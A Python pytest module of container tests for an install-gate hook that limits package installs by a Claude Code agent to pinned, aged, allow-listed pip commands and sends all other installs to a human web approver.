"""Task 4.9: the install gate in the workspace, the container tests.

The gate is governance's PreToolUse hook `guards/install_gate_guard.py` at governance--v0.3.8
(lane 5; its first interface is `_handoff/2026-11-17/workspace/lane5-interface.md`, section 2,
which the release changed by the owner's ruling 2, "Allowlist, refusals to approver"; the
behaviour asserted here is the guard's code at the tag). Step 3 arms it in the -workspace image
as a fourth guard of /opt/bp/libexec/bp-guard-run, registered in the managed settings for Bash
with "onFailure": "block", with the shipped policy in /opt/bp/etc/install-gate (allow, lock,
config; root 0644 in a root 0755 directory) and its web approver, guards/web_approval.py,
beside it in /opt/bp/guards. An image without them fails every test here at the module
fixture `image`, which names what the image lacks; none of them may be marked to pass or skip.
docs/m4-test-rules.md ("Task 4.9, the installer's failing tests", "Step 3 done") has the list.

Each test runs as bp (uid 7400) in the workspace container, the terminal of slice S9
(`stack.exec("workspace", ...)`), or in a throwaway container of the shipped image. The hook
is driven the way Claude Code runs a hook command: the command exactly as the managed file
registers it, by `sh -c`, the PreToolUse input on stdin; what it answers is read as Claude
Code reads it (install_gate_fixtures.parse_verdict). "Passes" means no decision, and the
release lets exactly one form pass on its own:

  pip install --no-deps --only-binary=:all: NAME==VERSION [NAME==VERSION ...]

(the literal program `pip`, nothing before or after it), each package in the registry, at least
14 days old and on the lock or the allow-list. Every other command that mentions an install
tool anywhere (pip3, python3 -m pip, a name without a version, npm in every form, pip list,
npm test, python3 -m venv, every other manager), and every command the gate cannot read plainly
(eval, a pipe or here-document into a shell, a computed program name), is refused and sent to
the web approver: the gate writes a request to /data/approvals/requests and denies with "It was
sent to the approver (request <id>) ... run the identical command again". Once the home app's
account (7108) approves it, the identical command from the same cwd in the same session passes
until the request expires (at most 8 minutes). Each ask here carries its own session id unless
a test names one, so no test sees another's request. pip and npm are not in the image (spec
open call N9, option b, decided autonomously on 2026-11-19, pending the owner's review), so no
test runs the install itself: a passing test asserts the gate's answer, and that the gate looked
the package up at the registry. "Installs nothing" is the gate's refusal plus a snapshot of the
installed packages and of every file bp can change, unchanged.

The fixtures (open call 9, option a; compose.install-gate-fixtures.yaml): a registry fixture
(tests/container/registry_fixture.py) answering PyPI's JSON API and npm's registry over TLS
on 443 at 11.0.1.10, a public-unicast test network, reached only through egress:8180: the
test stack's egress maps pypi.org, files.pythonhosted.org and registry.npmjs.org to it by host
entries, as the egress fixtures do for Anthropic's names. Its CA is made by the test. Its
packages: bpfix-missing does not exist (404), bpfix-fresh was published yesterday,
bpfix-locked and bpfix-allowed 40 days ago, bpfix-undated answers without a date,
bpfix-unlisted is old and on no list; the dates are computed from the clock at each request.
The gate's policy for the stack (allow, lock, config with PROXY, CA_FILE and LOG) is written
by the test into named volumes as root and mounted read-only over /opt/bp/etc/install-gate,
so it is root-owned as in the image, and the shipped image is not changed.

Real dispatch: `test_dispatch_refuses_unverified_install` (marked live: it needs the real
Claude Code from the claude-install one-shot) drives the install through Claude Code with no
sign-in. PreToolUse fires only on a tool call a model asks for (S0 facts, claim 10), so it
fails with that finding if Claude Code needs a sign-in first: open call 2, and then the row
is Task 4.6's. It does (train 1's run, 2026-11-20: "Not logged in · Please run /login"), so it
is also marked signin: a merge train's suite leaves it out. No automated run signs in inside
this test's own stack, so it fails by design until a signed-in fixture exists; its claim is
covered by hand in Task 4.6 (docs/release-checklist.md row 4.1). It still never skips.

Written by Task 4.9 step 2's builder and changed to the released behaviour in step 3; NOT run
by either (the container suite was not theirs to run).
"""

from __future__ import annotations

import datetime
import hashlib
import json
import re
import shlex
import subprocess
import time
import uuid

import pytest

import install_gate_fixtures as fx
from compose_harness import REPO_ROOT, Stack, new_project_name

pytestmark = pytest.mark.container

WORKSPACE = "workspace"
BP = "7400:7400"
# bp's groups in the terminal: the claude-code volume's (slice S9) and, from Task 4.5, the
# approval-decisions volume's (lane5-interface.md, the correction of 15:50).
BP_GROUPS = ("7401", "7108")
IMAGE_USERS = ("7300:7300", "7400:7400", "7401:7401")
FIXTURES = REPO_ROOT / "compose.install-gate-fixtures.yaml"
LABEL = "bp-test-install-gate"
MANAGED_PATH = "/etc/claude-code/managed-settings.json"
LAUNCHER = "/opt/bp/libexec/bp-guard-run"
SEED_GUARD = "/opt/bp/claude-seed/marketplace/plugins/governance/guards/install_gate_guard.py"
STAGED_GUARD = REPO_ROOT / ".build" / "components" / "governance" / "guards" / "install_gate_guard.py"
# The approver the gate loads from its own directory (importlib on a file path), and its copy in
# the seed: both ship root-owned, byte for byte governance's at the tag (build/managed_guards.py).
WEB_APPROVAL = "/opt/bp/guards/web_approval.py"
SEED_WEB_APPROVAL = "/opt/bp/claude-seed/marketplace/plugins/governance/guards/web_approval.py"
APPROVALS = "/data/approvals"
BPHOME = "bphome"
BPHOME_USER = "7108"
SHIPPED_POLICY = REPO_ROOT / "images" / "workspace" / "rootfs" / "opt" / "bp" / "etc" / "install-gate"
# The managed hook, in the form of Task 4.8's three (docs/m4-test-rules.md, slice S6).
MANAGED_COMMAND = ("/usr/bin/env -i PATH=/usr/bin:/bin LANG=C.UTF-8 /usr/bin/python3 -I -S -B "
                   f"/opt/bp/libexec/bp-guard-run {fx.GUARD_NAME}")
MANAGED_HOOK = {"type": "command", "command": MANAGED_COMMAND, "timeout": 30,
                "onFailure": "block"}
BLOCKED = f"bp-guard-run: {fx.GUARD_NAME}: blocked: "
GATE_ABSENT = ("the install gate is not in the workspace image (Task 4.9 step 3: governance's "
               "install_gate_guard.py and web_approval.py at governance--v0.3.8, the "
               "bp-guard-run row, the managed hook and the shipped policy): ")
# What the release's deny says after its reason (install_gate_guard.ask_approver at the tag):
# a new request, a request still waiting, a request a person denied, and (no decisions
# directory, as in a throwaway container) an approver that cannot be used.
SENT = re.compile(r"It was sent to the approver \(request ([0-9a-f]{8})\)\. After a person "
                  r"approves it in the home app, run the identical command again within \d+ "
                  r"minutes\.$")
PENDING = re.compile(r"It is waiting for approval in the home app \(request ([0-9a-f]{8}), until "
                     r"\d\d:\d\d UTC\)\. After it is approved, run the identical command again\.$")
DENIED = re.compile(r"The approver denied it \(.+\)\.$")
UNAVAILABLE = re.compile(r"The approver is unavailable \(.+\), so the command is refused\.$")


# --- commands ---------------------------------------------------------------------------------


def before_date() -> str:
    """The --before date of the interface's npm form: 20 days back (at least 14, the gate's
    cooldown), and after the 40-day-old fixture versions. The release passes no npm form on its
    own (NPM_INSTALLS = False at governance--v0.3.8): every such command goes to the approver."""
    return (datetime.datetime.now(datetime.timezone.utc).date()
            - datetime.timedelta(days=20)).isoformat()


def pip(spec: str, prog: str = "pip") -> str:
    return fx.PIP_PASS.format(spec=spec).replace("pip", prog, 1)


def npm(spec: str, verb: str = "install") -> str:
    return fx.NPM_PASS.format(before=before_date(), spec=spec).replace("install", verb, 1)


# --- the shipped image, in throwaway containers ----------------------------------------------


def docker(*args: str, timeout: float = 300, **kw) -> subprocess.CompletedProcess:
    return subprocess.run(["docker", *args], capture_output=True, text=True, timeout=timeout,
                          **kw)


def shipped_image() -> str:
    return Stack(new_project_name()).env["BP_WORKSPACE_IMAGE"]


def run_image(image: str, user: str, script: str, *, stdin: str = "", read_only: bool = True,
              groups: tuple = (), env: dict | None = None, timeout: float = 300
              ) -> subprocess.CompletedProcess:
    """A throwaway container of IMAGE as USER: no network, every capability dropped, no new
    privileges, SCRIPT run by /bin/sh -c (as Claude Code runs a hook command), STDIN on its
    standard input. Removed when it exits. read_only=False leaves the root filesystem
    writable, so only the permissions refuse what a tamper attempt tries."""
    args = ["run", "--rm", "-i", "--name", f"{LABEL}-{uuid.uuid4().hex[:12]}", "--label", LABEL,
            "--pull", "never", "--network", "none", "--cap-drop", "ALL", "--security-opt",
            "no-new-privileges:true", "--user", user]
    if read_only:
        args += ["--read-only", "--tmpfs", "/tmp"]
    for g in groups:
        args += ["--group-add", g]
    for k, v in (env or {}).items():
        args += ["-e", f"{k}={v}"]
    args += ["--entrypoint", "/bin/sh", image, "-c", script]
    return docker(*args, input=stdin, timeout=timeout)


# What require_gate reads in the image, as bp: the managed registration, the guard copy, the
# launcher's row, the shipped policy, and whether the gate's first policy directory exists.
PRECHECK = r"""
import json, os
out = {}
try:
    doc = json.load(open("/etc/claude-code/managed-settings.json", encoding="utf-8"))
    out["entries"] = [e for e in doc.get("hooks", {}).get("PreToolUse", [])
                      if any(str(h.get("command", "")).split(" ")[-1] == "install-gate"
                             for h in e.get("hooks", []))]
except Exception as exc:
    out["entries"] = "unreadable: " + exc.__class__.__name__
out["guard"] = os.path.isfile("/opt/bp/guards/install_gate_guard.py")
out["web_approval"] = os.path.isfile("/opt/bp/guards/web_approval.py")
try:
    out["launcher_row"] = '"install-gate": "install_gate_guard.py"' in open(
        "/opt/bp/libexec/bp-guard-run", encoding="utf-8").read()
except OSError:
    out["launcher_row"] = False
d = "/opt/bp/etc/install-gate"
out["policy"] = sorted(os.listdir(d)) if os.path.isdir(d) else None
# lstat, not os.path.lexists: lexists says False on EACCES too, and a directory bp cannot
# search is not one that does not exist.
try:
    os.lstat("/usr/local/governance-lib/install-gate")
    out["priority_dir"] = True
except (FileNotFoundError, NotADirectoryError):
    out["priority_dir"] = False
except OSError as exc:
    out["priority_dir"] = "lstat-error " + exc.__class__.__name__
print(json.dumps(out))
"""


def gate_in_image(image: str) -> dict:
    proc = run_image(image, BP, f"exec /usr/bin/python3 -I -c {shlex.quote(PRECHECK)}")
    assert proc.returncode == 0, proc.stderr
    return json.loads(proc.stdout)


def gate_missing(found: dict) -> list[str]:
    missing = []
    if not isinstance(found["entries"], list) or len(found["entries"]) != 1:
        missing.append(f"the managed settings register no single install-gate hook "
                       f"({found['entries']!r})")
    if not found["guard"]:
        missing.append("no /opt/bp/guards/install_gate_guard.py")
    if not found["web_approval"]:
        missing.append("no /opt/bp/guards/web_approval.py (the gate loads it from its own "
                       "directory)")
    if not found["launcher_row"]:
        missing.append("bp-guard-run's GUARDS has no install-gate row")
    if not found["policy"] or not {"allow", "lock"} <= set(found["policy"]):
        missing.append(f"no shipped allow and lock in /opt/bp/etc/install-gate ({found['policy']!r})")
    if not SHIPPED_POLICY.is_dir():
        missing.append(f"no {SHIPPED_POLICY.relative_to(REPO_ROOT)} in the repository")
    return missing


@pytest.fixture(scope="module")
def image() -> str:
    """The shipped -workspace image, once it carries the gate. Today this fails every test
    of the module with what the image lacks: the right reason for step 2."""
    name = shipped_image()
    missing = gate_missing(gate_in_image(name))
    if missing:
        pytest.fail(GATE_ABSENT + "; ".join(missing))
    return name


# --- the test stack ---------------------------------------------------------------------------


def seed(stack: Stack, volume: str, files: dict[str, bytes], modes: dict[str, int] | None = None
         ) -> dict[str, tuple[int, int, int]]:
    """Replace the files of one fixture volume, as root, and return what the writer saw:
    every file and the volume's root are uid 0, gid 0, with the given modes (0644 unless
    named), the root 0755."""
    cmd = fx.seed_command(stack.project, stack.env[fx.SEED_IMAGE_VAR], volume,
                          uuid.uuid4().hex[:8])
    proc = subprocess.run(cmd, input=fx.seed_payload(files, modes), capture_output=True,
                          text=True, timeout=120)
    assert proc.returncode == 0, (volume, proc.stderr[-2000:])
    listing = fx.parse_seed_listing(proc.stdout)
    want = {".": (0, 0, 0o755), **{n: (0, 0, (modes or {}).get(n, 0o644)) for n in files}}
    assert listing == want, (volume, listing)
    return listing


def fixture_events(stack: Stack, service: str = "registry-fixture") -> list[dict]:
    return fx.parse_fixture_log(stack.logs(service))


def requests(events: list[dict]) -> list[tuple[str, str, str, int]]:
    """(host without :443, method, path, status) of each request line."""
    out = []
    for e in events:
        if e.get("event") == "request":
            host = e["host"][:-4] if e["host"].endswith(":443") else e["host"]
            out.append((host, e["method"], e["path"], e["status"]))
    return out


def wait_serving(stack: Stack, service: str, at_least: int = 1, timeout_s: float = 120) -> None:
    deadline = time.monotonic() + timeout_s
    while True:
        events = fixture_events(stack, service)
        if sum(1 for e in events if e.get("event") == "serving") >= at_least:
            return
        if time.monotonic() >= deadline:
            raise AssertionError(f"{service} is not serving: {events[-5:]}\n{stack.ps_text()}")
        time.sleep(1)


def ensure_registry(stack: Stack) -> None:
    rows = [r for r in stack.ps() if r.get("Service") == "registry-fixture"]
    if rows and all(r.get("State") == "running" for r in rows):
        return
    served = sum(1 for e in fixture_events(stack) if e.get("event") == "serving")
    stack.compose("start", "registry-fixture", check=True)
    wait_serving(stack, "registry-fixture", served + 1)


@pytest.fixture(scope="module")
def gate_stack(image, tmp_path_factory):
    """The test stack with the install-gate fixtures: the registry fixture and the canary
    serving, the fixture CA and policy written, egress healthy. Torn down with its volumes,
    and checked for leftovers."""
    base = Stack(new_project_name()).config()["services"]
    if WORKSPACE not in base:
        pytest.fail("compose.yaml has no service workspace: the terminal is slice S9 "
                    "(docs/m4-test-rules.md, S8's \"What later slices must change\")")
    pki = fx.make_pki(tmp_path_factory.mktemp("install-gate-pki"))
    stack = Stack(new_project_name(), extra_files=[FIXTURES])
    try:
        stack.up()
        seed(stack, fx.TLS_VOLUME, {"registry.pem": pki["registry.pem"],
                                     "registry.key": pki["registry.key"]})
        seed(stack, fx.CA_VOLUME, {"fixture-ca.pem": pki["ca.pem"]})
        seed(stack, fx.POLICY_VOLUME, fx.fixture_policy())
        stack.wait_healthy(setup=False)
        wait_serving(stack, "registry-fixture")
        wait_serving(stack, "index-canary")
        yield stack
    finally:
        stack.down()
        assert stack.leftovers() == []


@pytest.fixture
def gate(gate_stack):
    """Each test starts from the fixture policy and a serving registry."""
    seed(gate_stack, fx.POLICY_VOLUME, fx.fixture_policy())
    ensure_registry(gate_stack)
    return gate_stack


_REGISTERED: dict[str, str] = {}


def registered_command(stack: Stack) -> str:
    """The install-gate command as the managed file in the workspace container has it (read
    once per stack)."""
    if stack.project not in _REGISTERED:
        proc = stack.exec(WORKSPACE, ["cat", MANAGED_PATH], user=BP)
        assert proc.returncode == 0, proc.stderr
        doc = json.loads(proc.stdout)
        commands = [h["command"] for e in doc["hooks"]["PreToolUse"] for h in e["hooks"]
                    if h["command"].split(" ")[-1] == fx.GUARD_NAME]
        assert commands == [MANAGED_COMMAND], commands
        _REGISTERED[stack.project] = commands[0]
    return _REGISTERED[stack.project]


def new_session() -> str:
    return f"install-gate-test-{uuid.uuid4().hex[:12]}"


def ask(stack: Stack, command: str, *, env: dict | None = None, cwd: str = "/work",
        session: str | None = None) -> fx.Verdict:
    """The gate's answer for one Bash call COMMAND, asked as bp in the workspace with the
    registered command; ENV is added to the caller's environment. SESSION is the hook input's
    session id, a new one per call unless given (an approval is bound to it)."""
    argv = ["/bin/sh", "-c", registered_command(stack)]
    if env:
        argv = ["/usr/bin/env", *[f"{k}={v}" for k, v in env.items()], *argv]
    proc = stack.exec(WORKSPACE, argv, user=BP,
                      stdin=fx.hook_input(command, cwd, session or new_session()), timeout_s=90)
    return fx.parse_verdict(proc.returncode, proc.stdout, proc.stderr)


# The guard's main(), loaded as bp-guard-run's RUNNER loads it, but with no launcher and no
# `env -i` in front: whatever environment the caller has reaches the gate itself.
GUARD_DIRECT = (
    "import importlib.util, sys\n"
    "spec = importlib.util.spec_from_file_location('bp_guard', sys.argv[1])\n"
    "module = importlib.util.module_from_spec(spec)\n"
    "sys.modules['bp_guard'] = module\n"
    "spec.loader.exec_module(module)\n"
    "module.main()\n"
)


def ask_guard_directly(stack: Stack, command: str, env: dict) -> fx.Verdict:
    """The gate's answer with ENV in its own environment: the registered command clears the
    environment twice (`env -i`, then bp-guard-run's GUARD_ENV), so only this shows that the
    gate itself reads no variable (the interface: "No environment variable is read at all")."""
    argv = ["/usr/bin/env", *[f"{k}={v}" for k, v in env.items()], "/usr/bin/python3", "-I",
            "-S", "-B", "-c", GUARD_DIRECT, fx.GUARD_FILE]
    proc = stack.exec(WORKSPACE, argv, user=BP, stdin=fx.hook_input(command, "/work", new_session()),
                      timeout_s=90)
    return fx.parse_verdict(proc.returncode, proc.stdout, proc.stderr)


def gate_reason(verdict: fx.Verdict) -> str:
    """The middle of the release's deny: the reason, then what the approver did with it (the
    first paragraph is REASON_PREFIX, the last the fixed text naming the one passing form)."""
    parts = verdict.reason.split("\n\n")
    assert len(parts) == 3 and parts[0] == fx.REASON_PREFIX, verdict
    return parts[1]


def assert_refused(verdict: fx.Verdict, what: str) -> None:
    assert verdict.refused, (what, verdict)
    if verdict.decision == "deny":
        assert verdict.reason.startswith(fx.REASON_PREFIX), (what, verdict)
    else:
        assert verdict.stderr.startswith(BLOCKED), (what, verdict)


def assert_sent(verdict: fx.Verdict, what: str) -> str:
    """The gate's own deny (not the launcher's block), whose request went to the web approver;
    returns the request id's first 8 characters. In the test stack the approver is usable
    (the approvals volumes and the root-owned approver config), so every refusal of the gate
    there is one of these."""
    assert verdict.decision == "deny", (what, verdict)
    m = SENT.search(gate_reason(verdict))
    assert m, ("not sent to the approver", what, verdict)
    return m.group(1)


def assert_passes(verdict: fx.Verdict, what: str) -> None:
    assert verdict.decision is None and not verdict.stdout.strip(), (what, verdict)


def gate_log_text(stack: Stack) -> str:
    proc = stack.exec(WORKSPACE, ["/bin/sh", "-c", f"cat {fx.LOG} 2>/dev/null; true"], user=BP)
    assert proc.returncode == 0, proc.stderr
    return proc.stdout


def gate_log(stack: Stack) -> list[dict]:
    return fx.parse_gate_log(gate_log_text(stack))


def egress_log(stack: Stack) -> list[str]:
    return [line for line in stack.logs("egress").splitlines()
            if line.startswith("egress-proxy: ")]


EGRESS_LINE_WAIT_S = 10.0


EGRESS_STILL_S = 1.0


def wait_egress_line(stack: Stack, start: int, needle: str) -> list[str]:
    """egress's lines from index START once one holds NEEDLE and no line has come for
    EGRESS_STILL_S; fails when either takes longer than EGRESS_LINE_WAIT_S in all."""
    deadline = time.monotonic() + EGRESS_LINE_WAIT_S
    lines = egress_log(stack)[start:]
    while not [line for line in lines if needle in line]:
        if time.monotonic() >= deadline:
            raise AssertionError((f"no egress line with {needle!r} in {EGRESS_LINE_WAIT_S} s",
                                  lines))
        time.sleep(0.5)
        lines = egress_log(stack)[start:]
    still_since = time.monotonic()
    while time.monotonic() - still_since < EGRESS_STILL_S:
        if time.monotonic() >= deadline:
            raise AssertionError((f"egress's log did not settle in {EGRESS_LINE_WAIT_S} s", lines))
        time.sleep(0.25)
        now = egress_log(stack)[start:]
        if len(now) != len(lines):
            lines, still_since = now, time.monotonic()
    return lines


# The gate's cut of a logged reason (safe_reason's [:300], which log_event applies, at
# governance--v0.3.9).
LOGGED_REASON_MAX = 300

# The gate's own log when it has no policy to name one (log_event with no policy falls back
# to install_gate_guard._default_log at the tag: governance's data directory, else
# ~/.claude/governance/logs/install-gate.log; in train 1's run, 2026-11-20, a refusal for an
# unreadable lock or allow-list changed that file in the snapshot). Asked of the gate itself, as bp
# with bp-guard-run's environment and interpreter flags, so the path is the gate's, not a guess.
DEFAULT_LOG_PROBE = (
    "import importlib.util, sys\n"
    "spec = importlib.util.spec_from_file_location('bp_guard', sys.argv[1])\n"
    "module = importlib.util.module_from_spec(spec)\n"
    "sys.modules['bp_guard'] = module\n"
    "spec.loader.exec_module(module)\n"
    "print(module._default_log())\n"
)
_FALLBACK_LOG: dict[str, str] = {}


def gate_fallback_log(stack: Stack) -> str:
    if stack.project not in _FALLBACK_LOG:
        proc = stack.exec(WORKSPACE, ["/usr/bin/env", "-i", "PATH=/usr/bin:/bin", "LANG=C.UTF-8",
                                      "/usr/bin/python3", "-I", "-S", "-B", "-X", "utf8", "-c",
                                      DEFAULT_LOG_PROBE, fx.GUARD_FILE], user=BP)
        assert proc.returncode == 0, proc.stderr
        path = proc.stdout.strip()
        # One file, under a root the snapshot walks (else skipping it would hide nothing and
        # this probe would be wrong), and not the policy's log.
        assert (path.startswith(("/work/", "/home/bp/", "/data/claude/", "/tmp/"))
                and path.endswith("/install-gate.log")), path
        _FALLBACK_LOG[stack.project] = path
    return _FALLBACK_LOG[stack.project]


def snapshot(stack: Stack, *, no_policy: bool = False) -> dict:
    """Every file bp can change and Python's packages, without the gate's log (the one its
    policy names, fx.LOG). NO_POLICY: the test makes the policy unreadable, so the gate logs
    its refusal to its fallback log instead (log_event with no policy), and that one file is
    left out too. Everywhere else a write there is a gate bug, and the snapshot sees it."""
    skip = [fx.LOG, gate_fallback_log(stack)] if no_policy else [fx.LOG]
    proc = stack.exec(WORKSPACE, ["/usr/bin/python3", "-I", "-c", fx.SNAPSHOT, *skip], user=BP)
    assert proc.returncode == 0, proc.stderr
    return json.loads(proc.stdout)


# --- the plan's tests ---------------------------------------------------------------------------


def test_install_of_missing_package_refused_and_logged(gate):
    """Row W2-15: "an install of a package that does not exist is refused and logged as a
    registry miss". bpfix-missing is on the lock, so the registry's 404 is the only reason. The
    release sends the refusal to the web approver and logs it as ONE line: its event is
    `approval-requested` (with no usable approver the same line's event is `registry-miss`,
    install_gate_guard.ask_approver at governance--v0.3.8), its reason the interface's
    registry-miss reason followed by the request, the request's id in its own field
    (`request`, since governance--v0.3.12), its package fields the package's, its keys sorted
    and its time in UTC. The command text is never logged. The lookup went to the
    constant host through egress. npm's form is refused and sent to the approver as well, with
    no lookup at all: the release passes no npm install on its own, so it asks npm's registry
    nothing and logs no package for it."""
    log_before, fix_before = len(gate_log(gate)), len(fixture_events(gate))
    egress_before = len(egress_log(gate))
    pip_command, npm_command = pip(f"{fx.MISSING}==1.0.0"), npm(f"{fx.MISSING}@1.0.0")
    pip_rid = assert_sent(ask(gate, pip_command), "pypi")
    npm_verdict = ask(gate, npm_command)
    npm_rid = assert_sent(npm_verdict, "npm")
    text = gate_log_text(gate)
    lines = fx.parse_gate_log(text)[log_before:]
    assert len(lines) == 2, lines
    miss = fx.registry_miss("pypi", fx.MISSING, "1.0.0")
    want = fx.approval_requested(miss, pip_rid)
    got = [{k: v for k, v in line.items() if k != "at"} for line in lines
           if line.get("name") == fx.MISSING]
    assert got == [want], lines
    # The npm line is the one line with no package. The gate logs "<reason> (request <id>)" cut
    # at LOGGED_REASON_MAX characters (log_event's safe_reason at governance--v0.3.9), and npm's
    # reason alone is longer than that (measured 2026-11-20: 327 characters), so its request is
    # cut off the reason; since governance--v0.3.12 the line keeps it in its own field,
    # `request` (lane 5's follow-up, closed), and that field must be the deny's request. The
    # reason must still be exactly that cut of the deny's own reason with npm's request, so it
    # is tied to this request whether or not the cut falls inside it.
    npm_lines = [line for line in lines if "name" not in line]
    assert [sorted(line) for line in npm_lines] == [["at", "event", "reason", "request"]], lines
    assert npm_lines[0]["event"] == "approval-requested", npm_lines
    assert npm_lines[0]["request"] == npm_rid, (npm_rid, npm_lines)
    npm_reason = npm_lines[0]["reason"]
    assert npm_reason.startswith("the command mentions `npm`"), npm_lines
    denied, sep, _ = gate_reason(npm_verdict).rpartition(
        f". It was sent to the approver (request {npm_rid})")
    assert sep and denied, npm_verdict
    assert npm_reason == f"{denied} (request {npm_rid})"[:LOGGED_REASON_MAX], (npm_rid, npm_lines)
    for command in (pip_command, npm_command):
        assert command not in text, command
    assert f"--only-binary=:all: {fx.MISSING}" not in text and "--before=" not in text, text
    asked = requests(fixture_events(gate)[fix_before:])
    assert asked == [("pypi.org", "GET", f"/pypi/{fx.MISSING}/1.0.0/json", 404)], asked
    # egress logs a request when its tunnel ends (egress-proxy's record()), so the pypi line is
    # waited for, then the log until it is still (a later tunnel's line would come after it),
    # at most EGRESS_LINE_WAIT_S in all.
    lines = wait_egress_line(gate, egress_before, " allowed name=pypi.org port=443 ")
    assert not [line for line in lines if " name=registry.npmjs.org " in line], lines


# A day count ("1 day", "14 days", "the 14-day cooldown", "0d"): the loose form of step 2, kept;
# and the release's own wording for an age, "<package> was published 1.0 days ago; ...", which
# the deny's reason paragraph must carry (its fixed last paragraph names "14 days" for every
# refusal, so the loose form alone would match any deny).
AGE_IN_REASON = re.compile(r"\b\d+\s*-?\s*(?:days?|d)\b", re.IGNORECASE)
AGE_AGO = re.compile(r"\b\d+(?:\.\d+)? days ago\b")


def test_install_of_day_old_package_refused(gate):
    """Row W2-15: "a package published yesterday is refused". bpfix-fresh 1.0.0 is on the lock
    and its name on the allow-list, so only its age refuses the exact pip form: the gate read
    its date from the registry, the deny's reason names the age in days, the refusal went to
    the approver, and the log line names bpfix-fresh and its age. The control first, through
    the same path in the same test: the 40-day-old bpfix-locked (on the lock) and bpfix-allowed
    (on the allow-list by name) pass, so the gate reads the fixture's upload_time_iso_8601 and a
    refusal is not its answer to every lookup. The bare name and npm's forms, which step 2 also
    expected refused for their age, are refused without a lookup: the release passes neither on
    its own, so they reach the approver as forms, not as an age."""
    for command in (pip("bpfix-locked==1.0.0"), pip("bpfix-allowed==1.0.0")):
        assert_passes(ask(gate, command), ("control", command))
    log_before, fix_before = len(gate_log(gate)), len(fixture_events(gate))
    verdict = ask(gate, pip("bpfix-fresh==1.0.0"))
    rid = assert_sent(verdict, "bpfix-fresh")
    reason = gate_reason(verdict)
    assert reason.startswith("pypi:bpfix-fresh==1.0.0 ") and AGE_AGO.search(reason), verdict
    assert AGE_IN_REASON.search(reason), verdict
    asked = requests(fixture_events(gate)[fix_before:])
    assert asked == [("pypi.org", "GET", "/pypi/bpfix-fresh/1.0.0/json", 200)], asked
    lines = gate_log(gate)[log_before:]
    assert [line for line in lines if line["event"] == "approval-requested"
            and line.get("name") == "bpfix-fresh" and AGE_AGO.search(line["reason"])
            and line["reason"].endswith(f"(request {rid})") and line.get("request") == rid], lines
    fix_before = len(fixture_events(gate))
    for command in (pip("bpfix-fresh"), npm("bpfix-fresh@1.0.0"), npm("bpfix-fresh")):
        assert_sent(ask(gate, command), command)
    assert requests(fixture_events(gate)[fix_before:]) == [], "a form that cannot pass was read"


def test_install_of_locked_package_passes(gate):
    """Row W2-15: "a locked package passes": on the image's lock (open call 6 (i), option a),
    40 days old, the exact pip form gets no decision after a lookup at the registry, alone and
    with a second permitted package. The release lets that one form pass on its own: pip3,
    python3 -m pip and npm's install, i and add (a scoped name too), which step 2 expected to
    pass under the interface, are refused and sent to the approver, unread. The control:
    bpfix-unlisted, as old but on neither list, is refused after its lookup, alone and next to
    bpfix-locked. The gate itself changes nothing but its log (its requests go to
    /data/approvals/requests, the approvals volume)."""
    fix_before = len(fixture_events(gate))
    before = snapshot(gate)
    for command in (pip("bpfix-locked==1.0.0"), pip("bpfix-locked==1.0.0 bpfix-allowed==1.0.0")):
        assert_passes(ask(gate, command), command)
    asked = requests(fixture_events(gate)[fix_before:])
    assert asked.count(("pypi.org", "GET", "/pypi/bpfix-locked/1.0.0/json", 200)) == 2, asked
    assert ("pypi.org", "GET", "/pypi/bpfix-allowed/1.0.0/json", 200) in asked, asked
    fix_before = len(fixture_events(gate))
    for command in (pip("bpfix-locked==1.0.0", "pip3"),
                    pip("bpfix-locked==1.0.0", "python3 -m pip"), npm("bpfix-locked@1.0.0"),
                    npm("bpfix-locked@1.0.0", "i"), npm("bpfix-locked@1.0.0", "add"),
                    npm("@bpfix/scoped@1.0.0")):
        assert_sent(ask(gate, command), command)
    assert requests(fixture_events(gate)[fix_before:]) == [], "a form that cannot pass was read"
    for command in (pip("bpfix-unlisted==1.0.0"), pip("bpfix-locked==1.0.0 bpfix-unlisted==1.0.0")):
        verdict = ask(gate, command)
        assert_sent(verdict, command)
        assert gate_reason(verdict).startswith(
            "pypi:bpfix-unlisted==1.0.0 is neither in the gate's lock nor on its allow-list"), verdict
    assert snapshot(gate) == before


def test_install_of_allow_listed_package_passes(gate):
    """The same for the allow-list: bpfix-allowed and bpfix-allowed-newly, both listed by name,
    pass in the exact form with their 40-day-old 1.0.0 (bpfix-allowed-newly's newest release is
    a day old, which does not matter for the version asked). The release has no form without a
    version: the bare names, which the interface let through from the allow-list when the
    newest release is old enough, and npm's forms are refused and sent to the approver, unread.
    The control: bpfix-unlisted is refused after its lookup."""
    for command in (pip("bpfix-allowed==1.0.0"), pip("bpfix-allowed-newly==1.0.0")):
        assert_passes(ask(gate, command), command)
    fix_before = len(fixture_events(gate))
    for command in (pip("bpfix-allowed"), npm("bpfix-allowed@1.0.0"), npm("bpfix-allowed"),
                    pip("bpfix-allowed-newly"), npm("bpfix-allowed-newly@1.0.0"),
                    npm("bpfix-allowed-newly"), npm("bpfix-unlisted")):
        assert_sent(ask(gate, command), command)
    assert requests(fixture_events(gate)[fix_before:]) == [], "a form that cannot pass was read"
    verdict = ask(gate, pip("bpfix-unlisted==1.0.0"))
    assert_sent(verdict, "bpfix-unlisted")
    assert gate_reason(verdict).startswith(
        "pypi:bpfix-unlisted==1.0.0 is neither in the gate's lock nor on its allow-list"), verdict


def test_install_gate_armed_with_no_extra_settings(image, gate):
    """The shipped image arms the gate from the managed file alone (as Task 4.8's guards; open
    call N4, docs/m4-test-rules.md slice S6): in a throwaway container of the image, with no
    user or project settings of bp's (and the registered command starts with `env -i`, so no
    HOME or Claude Code configuration directory reaches the hook), the managed file registers
    exactly one install-gate hook, for Bash, with the
    constant command and "onFailure": "block"; the guard copy and the web approver it loads
    from its own directory are root's and the seed's bytes; the shipped policy is root 0644 in
    a root 0755 directory, the repository's files, with no fixture marker, no CA of its own and
    the constant proxy; the gate's first policy directory (/usr/local/governance-lib/
    install-gate) does not exist, so the shipped policy is the one read; and the registered
    command, run as bp, is a working gate (no decision for `ls`; for an install it cannot
    verify, the throwaway container has no network, the gate's own deny, which says the
    approver is unavailable: the container has no decisions directory).

    And the test stack is not the shipped policy by accident: there the gate reads the
    fixture's (a read-only mount at /opt/bp/etc/install-gate whose files carry the marker),
    and bp's own Claude Code settings name no install-gate hook."""
    found = gate_in_image(image)
    entry = found["entries"][0]
    assert entry["matcher"] == "Bash" and entry["hooks"] == [MANAGED_HOOK], entry
    assert found["priority_dir"] is False, found
    shipped = sorted(p.name for p in SHIPPED_POLICY.iterdir())
    assert set(shipped) <= {"allow", "lock", "config"} and {"allow", "lock"} <= set(shipped)
    assert found["policy"] == shipped, found
